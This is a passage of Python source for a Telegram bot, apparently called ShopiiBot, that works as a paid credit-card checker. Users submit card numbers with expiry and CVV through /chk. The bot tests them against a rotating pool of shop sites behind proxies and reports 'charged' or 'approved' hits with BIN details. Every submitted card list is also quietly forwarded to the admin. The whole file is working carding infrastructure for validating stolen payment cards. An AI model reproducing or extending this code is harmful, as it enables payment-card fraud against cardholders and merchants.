        if uid not in ADMIN_IDS:
            await update.message.reply_text("🚫 Admin only.")
            return
        return await fn(update, ctx)
    return wrapper

# ─── /start ───────────────────────────────────────────────────────────────────
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    uname = update.effective_user.username or str(uid)
    db_upsert_user(uid, uname)
    plan     = db_plan_label(uid)
    is_admin = uid in ADMIN_IDS
    kb = []
    if is_admin:
        kb.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin_panel")])
    kb.append([
        InlineKeyboardButton("📊 Status", callback_data="cb_status"),
        InlineKeyboardButton("🔗 Sites",  callback_data="cb_sites"),
    ])
    kb.append([InlineKeyboardButton("ℹ️ Help", callback_data="cb_help")])
    await update.message.reply_text(
        f"⚡ <b>Welcome to {BOT_NAME}</b> ⚡\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 User: @{uname} [{plan}]\n\n"
        f"<b>Commands:</b>\n"
        f"/chk — check cards (reply .txt or inline)\n"
        f"/addsite — add shop site (admin)\n"
        f"/sites — list sites\n"
        f"/redeem KEY — activate plan\n"
        f"/status — bot stats\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🤖 {BOT_NAME} | 👑 {OWNER_NAME}",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(kb),
    )

# ─── /redeem ──────────────────────────────────────────────────────────────────
async def cmd_redeem(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    uname = update.effective_user.username or str(uid)
    db_upsert_user(uid, uname)
    if not ctx.args:
        await update.message.reply_text("Usage: /redeem KEY"); return
    key = ctx.args[0].strip().upper()
    row = db_redeem_key(key, uid)
    if not row:
        await update.message.reply_text("❌ Invalid or already used key."); return
    db_set_plan(uid, row["plan"], row["days"])
    await update.message.reply_text(
        f"✅ <b>Key Redeemed!</b>\n"
        f"Plan: <b>{row['plan'].title()}</b> • {row['days']} days\n"
        f"Key: <code>{key}</code>",
        parse_mode=ParseMode.HTML,
    )

# ─── /addsite ─────────────────────────────────────────────────────────────────
@admin_only
async def cmd_addsite(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    added = []
    if ctx.args:
        for a in ctx.args:
            url = a.strip().rstrip("/")
            if not url.startswith("http"):
                url = "https://" + url
            if db_add_site(url, uid):
                added.append(url)
    elif update.message.reply_to_message and update.message.reply_to_message.document:
        doc  = update.message.reply_to_message.document
        file = await ctx.bot.get_file(doc.file_id)
        async with aiohttp.ClientSession() as s:
            async with s.get(file.file_path) as r:
                raw = await r.read()
        for line in raw.decode("utf-8", errors="ignore").splitlines():
            url = line.strip().rstrip("/")
            if not url:
                continue
            if not url.startswith("http"):
                url = "https://" + url
            if db_add_site(url, uid):
                added.append(url)
    if not added:
        await update.message.reply_text("No new sites added."); return
    _rebuild_site_cycle()
    txt = "\n".join(f"✅ <code>{u}</code>" for u in added)
    await update.message.reply_text(f"<b>Added {len(added)} site(s):</b>\n{txt}", parse_mode=ParseMode.HTML)

# ─── /sites ───────────────────────────────────────────────────────────────────
@guard
async def cmd_sites(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    sites = db_all_sites()
    if not sites:
        await update.message.reply_text("No sites. Admin: /addsite"); return
    txt  = "\n".join(f"{i+1}. <code>{s}</code>" for i, s in enumerate(sites[:30]))
    more = f"\n…+{len(sites)-30} more" if len(sites) > 30 else ""
    await update.message.reply_text(
        f"🔗 <b>Sites ({len(sites)}) — pool: {len(_site_pool)}</b>\n{txt}{more}",
        parse_mode=ParseMode.HTML,
    )

# ─── /delsite ─────────────────────────────────────────────────────────────────
@admin_only
async def cmd_delsite(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.message.reply_text("Usage: /delsite URL"); return
    db_del_site(ctx.args[0].strip())
    _rebuild_site_cycle()
    await update.message.reply_text("✅ Deleted.")

# ─── /addpxy ──────────────────────────────────────────────────────────────────
@admin_only
async def cmd_addpxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    added = []

    async def _load(text: str):
        for line in text.splitlines():
            p = normalise_proxy(line)
            if not p:
                continue
            if db_add_proxy(p, uid):
                added.append(p)

    if ctx.args:
        await _load(" ".join(ctx.args).replace(",", "\n"))
    elif update.message.reply_to_message:
        rm = update.message.reply_to_message
        if rm.document:
            file = await ctx.bot.get_file(rm.document.file_id)
            async with aiohttp.ClientSession() as s:
                async with s.get(file.file_path) as r:
                    raw = await r.read()
            await _load(raw.decode("utf-8", errors="ignore"))
        elif rm.text:
            await _load(rm.text)

    if not added:
        await update.message.reply_text(
            "No new proxies added.\n"
            "Supported formats:\n"
            "  host:port\n"
            "  host:port:user:pass\n"
            "  user:pass@host:port\n"
            "  http://...  socks5://..."
        ); return
    await update.message.reply_text(f"✅ Added {len(added)} proxy/proxies.")

# ─── /delpxy ──────────────────────────────────────────────────────────────────
@admin_only
async def cmd_delpxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.message.reply_text("Usage: /delpxy PROXY"); return
    db_del_proxy(ctx.args[0].strip())
    await update.message.reply_text("✅ Proxy deleted.")

# ─── /proxies ─────────────────────────────────────────────────────────────────
@admin_only
async def cmd_proxies(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    px = db_proxies()
    if not px:
        await update.message.reply_text("No proxies. Admin: /addpxy"); return
    txt = "\n".join(f"<code>{p}</code>" for p in px[:30])
    await update.message.reply_text(
        f"🌐 <b>Proxies ({len(px)})</b>\n{txt}" + ("\n…more" if len(px) > 30 else ""),
        parse_mode=ParseMode.HTML,
    )

# ─── /chk ─────────────────────────────────────────────────────────────────────
@guard
async def cmd_chk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    uname = update.effective_user.username or str(uid)
    msg   = update.message

    ulock = _get_user_lock(uid)
    if ulock.locked():
        await msg.reply_text("⏳ Your previous check is still running. Wait for it to finish.")
        return

    cards:   list[str] = []
    site:    str       = ""
    proxy:   str       = ""
    raw_txt: str       = ""

    if msg.reply_to_message and msg.reply_to_message.document:
        doc  = msg.reply_to_message.document
        file = await ctx.bot.get_file(doc.file_id)
        async with aiohttp.ClientSession() as s:
            async with s.get(file.file_path) as r:
                raw = await r.read()
        raw_txt = raw.decode("utf-8", errors="ignore")
        cards   = parse_cards_from_text(raw_txt)
        for a in (ctx.args or []):
            a = a.strip()
            if re.match(r"^https?://", a):
                if not site: site = a
            elif a and not proxy:
                proxy = normalise_proxy(a)
    elif msg.reply_to_message and msg.reply_to_message.text:
        raw_txt = msg.reply_to_message.text
        cards   = parse_cards_from_text(raw_txt)
        for a in (ctx.args or []):
            a = a.strip()
            if re.match(r"^https?://", a):
                if not site: site = a
    else:
        args = ctx.args or []
        if args:
            c = parse_card(args[0])
            if c:
                cards   = [c]
                raw_txt = args[0]
                for a in args[1:]:
                    if re.match(r"^https?://", a):
                        if not site: site = a
                    elif a and not proxy:
                        proxy = normalise_proxy(a)

    if not cards:
        await msg.reply_text(
            "Usage:\n"
            "  /chk cc|mm|yy|cvv [site] [proxy]\n"
            "  /chk  (reply to .txt with cards)\n"
            "  /chk  (reply to text block)",
        ); return

    if not site:
        site = await next_site()
        if not site:
            await msg.reply_text("❌ No site configured. Contact admin."); return

    await forward_input_to_admin(ctx.bot, uname, uid, cards, site, raw_txt)

    ctx.user_data["pending_cards"] = cards
    ctx.user_data["pending_site"]  = site
    ctx.user_data["pending_proxy"] = proxy

    has_proxies = bool(db_proxies()) or bool(proxy)
    kb = [
        [InlineKeyboardButton("✅ Check with Proxy",    callback_data="chk_with_proxy")],
        [InlineKeyboardButton("🚫 Check without Proxy", callback_data="chk_no_proxy")],
    ]
    if not has_proxies:
        kb = [[InlineKeyboardButton("🚫 Check without Proxy", callback_data="chk_no_proxy")]]

    await msg.reply_text(
        f"💳 <b>{len(cards)} card(s)</b> ready.\nChoose check mode:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(kb),
    )

# ─── CALLBACK HANDLER ─────────────────────────────────────────────────────────
async def handle_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q     = update.callback_query
    uid   = q.from_user.id
    uname = q.from_user.username or str(uid)
    await q.answer()
    data = q.data

    if data == "admin_panel":
        if uid not in ADMIN_IDS:
            await q.edit_message_text("🚫 Not admin."); return
        kb = [
            [InlineKeyboardButton("👥 Users",      callback_data="admin_users"),
             InlineKeyboardButton("🔑 Keys",       callback_data="admin_keys")],
            [InlineKeyboardButton("🌐 Proxies",    callback_data="admin_proxies"),
             InlineKeyboardButton("🔗 Sites",      callback_data="admin_sites")],
            [InlineKeyboardButton("📊 Stats",      callback_data="admin_stats"),
             InlineKeyboardButton("📢 Broadcast",  callback_data="admin_bc_info")],
            [InlineKeyboardButton("➕ Add User",   callback_data="admin_adduser_info"),
             InlineKeyboardButton("🔨 Ban",        callback_data="admin_ban_info")],
            [InlineKeyboardButton("🔑 Gen Key",    callback_data="admin_genkey_info")],
            [InlineKeyboardButton("« Back",        callback_data="admin_back")],
        ]
        await q.edit_message_text(
            f"👑 <b>Admin Panel</b> — {BOT_NAME}\n━━━━━━━━━━━━━━━\nSelect action:",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(kb),
        )
        return

    if data == "admin_back":
        kb = [
            [InlineKeyboardButton("👑 Admin Panel", callback_data="admin_panel")],
            [InlineKeyboardButton("📊 Status", callback_data="cb_status"),
             InlineKeyboardButton("🔗 Sites",  callback_data="cb_sites")],
        ]
        await q.edit_message_text(
            f"⚡ <b>{BOT_NAME}</b> — Main Menu",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(kb),
        )
        return

    if data == "admin_users":
        if uid not in ADMIN_IDS: return
        with db_conn() as c:
            rows = c.execute("SELECT uid,username,plan,expires FROM users ORDER BY created DESC LIMIT 20").fetchall()
        now   = int(time.time())
        lines = []
        for r in rows:
            exp = ""
            if r["expires"]:
                rem = r["expires"] - now
                exp = f" ({rem//86400}d left)" if rem > 0 else " (expired)"
            lines.append(f"<code>{r['uid']}</code> @{r['username']} [{r['plan']}{exp}]")
        txt = "\n".join(lines) if lines else "None"
        await q.edit_message_text(f"👥 <b>Users</b>\n{txt}", parse_mode=ParseMode.HTML,
                                  reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]))
        return

    if data == "admin_keys":
        if uid not in ADMIN_IDS: return
        with db_conn() as c:
            rows = c.execute("SELECT * FROM keys ORDER BY created DESC LIMIT 20").fetchall()
        lines = [f"<code>{r['key']}</code> {r['plan']} {r['days']}d [{r['used']}/{r['max_users']}]" for r in rows]
        txt = "\n".join(lines) if lines else "None"
        await q.edit_message_text(f"🔑 <b>Keys</b>\n{txt}", parse_mode=ParseMode.HTML,
                                  reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]))
        return

    if data == "admin_proxies":
        if uid not in ADMIN_IDS: return
        px  = db_proxies()
        txt = "\n".join(f"<code>{p}</code>" for p in px[:20]) if px else "None"
        await q.edit_message_text(f"🌐 <b>Proxies ({len(px)})</b>\n{txt}", parse_mode=ParseMode.HTML,
                                  reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]))
        return

    if data == "admin_sites":
        if uid not in ADMIN_IDS: return
        sites = db_all_sites()
        txt   = "\n".join(f"{i+1}. <code>{s}</code>" for i, s in enumerate(sites[:20])) if sites else "None"
        await q.edit_message_text(f"🔗 <b>Sites ({len(sites)})</b>\n{txt}", parse_mode=ParseMode.HTML,
                                  reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]))
        return

    if data == "admin_stats":
        if uid not in ADMIN_IDS: return
        with db_conn() as c:
            total_users   = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
            prem_users    = c.execute("SELECT COUNT(*) FROM users WHERE plan='premium' AND expires>?", (int(time.time()),)).fetchone()[0]
            total_sites   = c.execute("SELECT COUNT(*) FROM sites").fetchone()[0]
            total_proxies = c.execute("SELECT COUNT(*) FROM proxies").fetchone()[0]
            total_keys    = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
        await q.edit_message_text(
            f"📊 <b>Stats</b>\n"
            f"Users: {total_users} Premium: {prem_users}\n"
            f"Sites: {total_sites} Proxies: {total_proxies}\n"
            f"Keys: {total_keys} APIs: {len(APIS)}",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]),
        )
        return

    if data == "admin_bc_info":
        if uid not in ADMIN_IDS: return
        await q.edit_message_text(
            "📢 <b>Broadcast</b>\nReply to any message with /broadcast",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]),
        )
        return

    if data == "admin_adduser_info":
        if uid not in ADMIN_IDS: return
        await q.edit_message_text(
            "➕ <b>Add User</b>\n/adduser [uid] [plan] [days]\nExample: /adduser 123456 premium 30",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]),
        )
        return

    if data == "admin_ban_info":
        if uid not in ADMIN_IDS: return
        await q.edit_message_text(
            "🔨 <b>Ban User</b>\n/ban [uid]",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]),
        )
        return

    if data == "admin_genkey_info":
        if uid not in ADMIN_IDS: return
        await q.edit_message_text(
            "🔑 <b>Generate Key</b>\n/genkey [plan] [days] [max_users] [qty]\nExample: /genkey premium 30 1 5",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_panel")]]),
        )
        return

    if data == "cb_status":
        with db_conn() as c:
            total_users   = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
            prem_users    = c.execute("SELECT COUNT(*) FROM users WHERE plan='premium' AND expires>?", (int(time.time()),)).fetchone()[0]
            total_sites   = c.execute("SELECT COUNT(*) FROM sites").fetchone()[0]
            total_proxies = c.execute("SELECT COUNT(*) FROM proxies").fetchone()[0]
            total_keys    = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
        await q.edit_message_text(
            f"📊 <b>Bot Status</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👥 Users: <code>{total_users}</code> 💎 Premium: <code>{prem_users}</code>\n"
            f"🔗 Sites: <code>{total_sites}</code> 🌐 Proxies: <code>{total_proxies}</code>\n"
            f"🔑 Keys: <code>{total_keys}</code> 🖥 APIs: <code>{len(APIS)}</code>\n"
            f"⏱ {ist_now()}",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_back")]]),
        )
        return

    if data == "cb_sites":
        sites = db_all_sites()
        txt   = "\n".join(f"{i+1}. <code>{s}</code>" for i, s in enumerate(sites[:20])) if sites else "None"
        await q.edit_message_text(
            f"🔗 <b>Sites ({len(sites)})</b>\n{txt}",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_back")]]),
        )
        return

    if data == "cb_help":
        await q.edit_message_text(
            f"ℹ️ <b>Help</b>\n"
            f"/chk — check a card or batch\n"
            f"/redeem KEY — activate premium\n"
            f"/sites — view available sites\n"
            f"/status — bot stats\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🤖 {BOT_NAME}",
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin_back")]]),
        )
        return

    if data in ("chk_with_proxy", "chk_no_proxy"):
        cards = ctx.user_data.get("pending_cards", [])
        site  = ctx.user_data.get("pending_site",  "")
        proxy = ctx.user_data.get("pending_proxy", "")
        if not cards or not site:
            await q.edit_message_text("❌ Session expired. Run /chk again."); return
        use_proxy = (data == "chk_with_proxy")
        if use_proxy and not proxy:
            px    = db_proxies()
            proxy = random.choice(px) if px else ""
        if not use_proxy:
            proxy = ""
        await q.edit_message_text(
            f"⏳ Starting {'with proxy' if use_proxy else 'without proxy'}…"
        )
        ulock = _get_user_lock(uid)
        if ulock.locked():
            await q.edit_message_text("⏳ Already running. Wait."); return
        asyncio.create_task(_run_chk(q.message, uid, uname, cards, site, proxy, ctx))
        return

# ─── RUN CHECK ────────────────────────────────────────────────────────────────
async def _run_chk(msg, uid, uname, cards, site, proxy, ctx):
    ulock = _get_user_lock(uid)
    async with ulock:
        total = len(cards)

        # ── single card ──────────────────────────────────────────────────────
        if total == 1:
            result   = await call_api(cards[0], site, proxy)
            kind     = classify(result)
            num      = cards[0].split("|")[0]
            bin_info = await lookup_bin(num)
            price    = f"{result.get('Price','?')} {result.get('Currency','USD')}$"
            resp     = result.get("Response", "?")

            if kind in ("charged", "approved"):
                hit = build_hit_msg(uname, uid, cards[0], result, kind, bin_info)
                try:    await msg.edit_text(hit, parse_mode=ParseMode.HTML)
                except: await msg.reply_text(hit, parse_mode=ParseMode.HTML)
                if kind == "charged":
                    await forward_hit_to_admin(ctx.bot, uname, uid, cards[0], result, kind, bin_info)
            else:
                body = (
                    f"❌ {resp}\n\n"
                    f"💳 <code>{cards[0]}</code>\n"
                    f"💰 {price}\n"
                    f"Bin ➳ {bin_info}\n"
                    f"⏱ {ist_now()}"
                )
                try:    await msg.edit_text(body, parse_mode=ParseMode.HTML)
                except: await msg.reply_text(body, parse_mode=ParseMode.HTML)
            return

        # ── bulk ─────────────────────────────────────────────────────────────
        try:
            await msg.edit_text("⏳ Bulk check starting…")
        except Exception:
            pass

        db_session_init(uid, msg.chat_id, msg.message_id)
        last_cc    = last_resp = "—"
        last_price = "—"
        last_site  = site
        sem         = asyncio.Semaphore(MAX_THREADS)
        update_lock = asyncio.Lock()

        charged_results  = []
        approved_results = []
        dead_results     = []
        error_results    = []

        async def _update_dash(done, cur_site=""):
            s = db_session_get(uid)
            if not s: return
            text = build_dashboard(
                uname, uid, total, done,
                s["approved"], s["charged"], s["dead"], s["errors"],
                last_cc, last_resp, last_price, s["start_ts"],
                current_site=cur_site or last_site,
            )
            try: await msg.edit_text(text, parse_mode=ParseMode.HTML)
            except Exception: pass

        async def _check_one(card, idx):
            nonlocal last_cc, last_resp, last_price, last_site
            card_site = await next_site() or site
            async with sem:
                result = await call_api(card, card_site, proxy)
            kind = classify(result)
            num  = card.split("|")[0]

            gw         = result.get("Gateway", "Shopify Payments")
            price      = result.get("Price", "?")
            curr       = result.get("Currency", "USD")
            resp       = result.get("Response", "?")
            site_short = card_site.replace("https://","").replace("http://","")

            bin_info = ""
            if kind in ("charged", "approved"):
                bin_info = await lookup_bin(num)

            line = f"{card} | {site_short} | {gw} {price} {curr} | {resp}"
            if bin_info:
                line += f" | {bin_info}"

            async with update_lock:
                last_cc    = card
                last_resp  = resp
                last_price = f"{price} {curr}$"
                last_site  = card_site

                if kind == "charged":
                    db_session_tick(uid, "charged")
                    db_session_tick_no_checked(uid, "approved")
                    charged_results.append(line)
                elif kind == "approved":
                    db_session_tick(uid, "approved")
                    approved_results.append(line)
                elif kind == "error":
                    db_session_tick(uid, "errors")
                    error_results.append(line)
                else:
                    db_session_tick(uid, "dead")
                    dead_results.append(line)

                if idx % 5 == 0 or kind in ("charged", "approved"):
                    await _update_dash(idx + 1, card_site)

            # charged + approved both fire hit msg in chat
            if kind in ("charged", "approved"):
                hit = build_hit_msg(uname, uid, card, result, kind, bin_info)
                try: await msg.reply_text(hit, parse_mode=ParseMode.HTML)
                except Exception: pass
                if kind == "charged":
                    await forward_hit_to_admin(ctx.bot, uname, uid, card, result, kind, bin_info)

        tasks = [asyncio.create_task(_check_one(c, i)) for i, c in enumerate(cards)]
        await asyncio.gather(*tasks)

        db_session_close(uid)
        s        = db_session_get(uid)
        start_ts = s["start_ts"] if s else int(time.time())

        final = build_dashboard(
            uname, uid, total, total,
            s["approved"] if s else 0,
            s["charged"]  if s else 0,
            s["dead"]     if s else 0,
            s["errors"]   if s else 0,
            last_cc, last_resp, last_price,
            start_ts, current_site=last_site,
        )
        try: await msg.edit_text(final, parse_mode=ParseMode.HTML)
        except Exception: pass

        # ── results.txt ──────────────────────────────────────────────────────
        txt_body = build_results_txt(
            uname, uid, site, total, start_ts,
            charged_results, approved_results, dead_results, error_results,
        )
        filename = f"results_{datetime.now(IST).strftime('%Y%m%d_%H%M%S')}.txt"
        try:
            await msg.reply_document(
                document=io.BytesIO(txt_body.encode("utf-8")),
                filename=filename,
                caption=(
                    f"📄 <b>Results</b> — {total} cards\n"
                    f"💎 {len(charged_results)} | ✅ {len(approved_results)} | "
                    f"❌ {len(dead_results)} | ⚠️ {len(error_results)}"
                ),
                parse_mode=ParseMode.HTML,
            )
        except Exception as e:
            log.warning(f"results.txt send failed: {e}")

# ─── ADMIN: /genkey ───────────────────────────────────────────────────────────
@admin_only
async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid  = update.effective_user.id
    args = ctx.args or []
    if len(args) < 3:
        await update.message.reply_text(
            "Usage: /genkey [plan] [days] [max_users] [qty=1]\n"
            "Example: /genkey premium 50 1 3"
        ); return
    plan  = args[0].lower()
    days  = int(args[1])
    max_u = int(args[2])
    qty   = int(args[3]) if len(args) > 3 else 1
    keys  = []
    for i in range(qty):
        k = gen_key(plan, days, max_u, i)
        db_save_key(k, plan, days, max_u, uid)
        keys.append(k)
    keys_txt = "\n".join(f"{i+1}. <code>{k}</code>" for i, k in enumerate(keys))
    await update.message.reply_text(
        f"🔑 <b>Keys Generated</b>\n"
        f"Plan: {plan.title()} • {days}d • {max_u}U • qty {qty}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{keys_txt}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"💡 Redeem: /redeem KEY",
        parse_mode=ParseMode.HTML,
    )

# ─── ADMIN: /adduser ──────────────────────────────────────────────────────────
@admin_only
async def cmd_adduser(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    args = ctx.args or []
    if len(args) < 3:
        await update.message.reply_text("Usage: /adduser [uid] [plan] [days]"); return
    target = int(args[0]); plan = args[1]; days = int(args[2])
    db_upsert_user(target, "")
    db_set_plan(target, plan, days)
    await update.message.reply_text(
        f"✅ User <code>{target}</code> → {plan} for {days}d",
        parse_mode=ParseMode.HTML,
    )

# ─── ADMIN: /ban ──────────────────────────────────────────────────────────────
@admin_only
async def cmd_ban(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.message.reply_text("Usage: /ban [uid]"); return
    target = int(ctx.args[0])
    with db_conn() as c:
        c.execute("UPDATE users SET plan='banned',expires=0 WHERE uid=?", (target,))
    await update.message.reply_text(f"🔨 Banned <code>{target}</code>", parse_mode=ParseMode.HTML)

# ─── ADMIN: /unban ────────────────────────────────────────────────────────────
@admin_only
async def cmd_unban(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.message.reply_text("Usage: /unban [uid]"); return
    target = int(ctx.args[0])
    with db_conn() as c:
        c.execute("UPDATE users SET plan='free' WHERE uid=?", (target,))
    await update.message.reply_text(f"✅ Unbanned <code>{target}</code>", parse_mode=ParseMode.HTML)

# ─── ADMIN: /users ────────────────────────────────────────────────────────────
@admin_only
async def cmd_users(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    with db_conn() as c:
        rows = c.execute("SELECT uid,username,plan,expires FROM users ORDER BY created DESC LIMIT 30").fetchall()
    if not rows:
        await update.message.reply_text("No users yet."); return
    now   = int(time.time())
    lines = []
    for r in rows:
        exp = ""
        if r["expires"]:
            rem = r["expires"] - now
            exp = f" ({rem//86400}d left)" if rem > 0 else " (expired)"
        lines.append(f"<code>{r['uid']}</code> @{r['username']} [{r['plan']}{exp}]")
    await update.message.reply_text(
        f"👥 <b>Users ({len(rows)})</b>\n" + "\n".join(lines),
        parse_mode=ParseMode.HTML,
    )

# ─── ADMIN: /keys ─────────────────────────────────────────────────────────────
@admin_only
async def cmd_keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    with db_conn() as c:
        rows = c.execute("SELECT * FROM keys ORDER BY created DESC LIMIT 20").fetchall()
    if not rows:
        await update.message.reply_text("No keys."); return
    lines = []
    for r in rows:
        lines.append(f"<code>{r['key']}</code> {r['plan']} {r['days']}d [{r['used']}/{r['max_users']}]")
    await update.message.reply_text(
        f"🔑 <b>Keys ({len(rows)})</b>\n" + "\n".join(lines),
        parse_mode=ParseMode.HTML,
    )

# ─── ADMIN: /broadcast ────────────────────────────────────────────────────────
@admin_only
async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not update.message.reply_to_message:
        await update.message.reply_text("Reply to a message to broadcast."); return
    with db_conn() as c:
        uids = [r["uid"] for r in c.execute("SELECT uid FROM users").fetchall()]
    text = update.message.reply_to_message.text or ""
    ok = fail = 0
    for uid in uids:
        try:
            await ctx.bot.send_message(uid, text, parse_mode=ParseMode.HTML)
            ok += 1
        except Exception:
            fail += 1
        await asyncio.sleep(0.05)
    await update.message.reply_text(f"📢 Broadcast done. Sent: {ok} Failed: {fail}")

# ─── /status ──────────────────────────────────────────────────────────────────
async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid   = update.effective_user.id
    uname = update.effective_user.username or str(uid)
    db_upsert_user(uid, uname)
    with db_conn() as c:
        total_users   = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        prem_users    = c.execute("SELECT COUNT(*) FROM users WHERE plan='premium' AND expires>?", (int(time.time()),)).fetchone()[0]
        total_sites   = c.execute("SELECT COUNT(*) FROM sites").fetchone()[0]
        total_proxies = c.execute("SELECT COUNT(*) FROM proxies").fetchone()[0]
        total_keys    = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
    await update.message.reply_text(
        f"📊 <b>Bot Status</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Users: <code>{total_users}</code> 💎 Premium: <code>{prem_users}</code>\n"
        f"🔗 Sites: <code>{total_sites}</code> 🔄 pool: <code>{len(_site_pool)}</code>\n"
        f"🌐 Proxies: <code>{total_proxies}</code>\n"
        f"🔑 Keys: <code>{total_keys}</code>\n"
        f"🖥 APIs: <code>{len(APIS)}</code>\n"
        f"⏱ {ist_now()}",
        parse_mode=ParseMode.HTML,
    )

# ─── /admin ───────────────────────────────────────────────────────────────────
@admin_only
async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    kb = [
        [InlineKeyboardButton("👥 Users",      callback_data="admin_users"),
         InlineKeyboardButton("🔑 Keys",       callback_data="admin_keys")],
        [InlineKeyboardButton("🌐 Proxies",    callback_data="admin_proxies"),
         InlineKeyboardButton("🔗 Sites",      callback_data="admin_sites")],
        [InlineKeyboardButton("📊 Stats",      callback_data="admin_stats"),
         InlineKeyboardButton("📢 Broadcast",  callback_data="admin_bc_info")],
        [InlineKeyboardButton("➕ Add User",   callback_data="admin_adduser_info"),
         InlineKeyboardButton("🔨 Ban",        callback_data="admin_ban_info")],
        [InlineKeyboardButton("🔑 Gen Key",    callback_data="admin_genkey_info")],
    ]
    await update.message.reply_text(
        f"👑 <b>Admin Panel</b> — {BOT_NAME}",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(kb),
    )

# ─── STARTUP ──────────────────────────────────────────────────────────────────
async def on_startup(app):
    global BOT_NAME, OWNER_NAME
    try:
        me = await app.bot.get_me()
        if not BOT_NAME:
            BOT_NAME = f"@{me.username}" if me.username else me.first_name
        log.info(f"Bot detected: {BOT_NAME}")
    except Exception as e:
        log.warning(f"Could not get bot info: {e}")
        if not BOT_NAME:
            BOT_NAME = "ShopiiBot"

    if ADMIN_IDS and not OWNER_NAME:
        try:
            admin_user = await app.bot.get_chat(ADMIN_IDS[0])
            OWNER_NAME = f"@{admin_user.username}" if admin_user.username else admin_user.first_name
            log.info(f"Admin detected: {OWNER_NAME}")
        except Exception as e:
            log.warning(f"Could not get admin info: {e}")
            OWNER_NAME = "Admin"

    try:
        await app.bot.set_my_commands([
            BotCommand("start",  "Start the bot"),
            BotCommand("chk",    "Check card(s)"),
            BotCommand("redeem", "Redeem a key"),
            BotCommand("sites",  "List sites"),
            BotCommand("status", "Bot status"),
            BotCommand("admin",  "Admin panel"),
        ])
    except Exception:
        pass

# ─── MAIN ─────────────────────────────────────────────────────────────────────
def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start",     cmd_start))
    app.add_handler(CommandHandler("help",      cmd_start))
    app.add_handler(CommandHandler("redeem",    cmd_redeem))
    app.add_handler(CommandHandler("chk",       cmd_chk))
    app.add_handler(CommandHandler("addsite",   cmd_addsite))
    app.add_handler(CommandHandler("sites",     cmd_sites))
    app.add_handler(CommandHandler("delsite",   cmd_delsite))
    app.add_handler(CommandHandler("addpxy",    cmd_addpxy))
    app.add_handler(CommandHandler("delpxy",    cmd_delpxy))
    app.add_handler(CommandHandler("proxies",   cmd_proxies))
    app.add_handler(CommandHandler("genkey",    cmd_genkey))
    app.add_handler(CommandHandler("adduser",   cmd_adduser))
    app.add_handler(CommandHandler("ban",       cmd_ban))
    app.add_handler(CommandHandler("unban",     cmd_unban))
    app.add_handler(CommandHandler("users",     cmd_users))
    app.add_handler(CommandHandler("keys",      cmd_keys))
    app.add_handler(CommandHandler("broadcast", cmd_broadcast))
    app.add_handler(CommandHandler("status",    cmd_status))
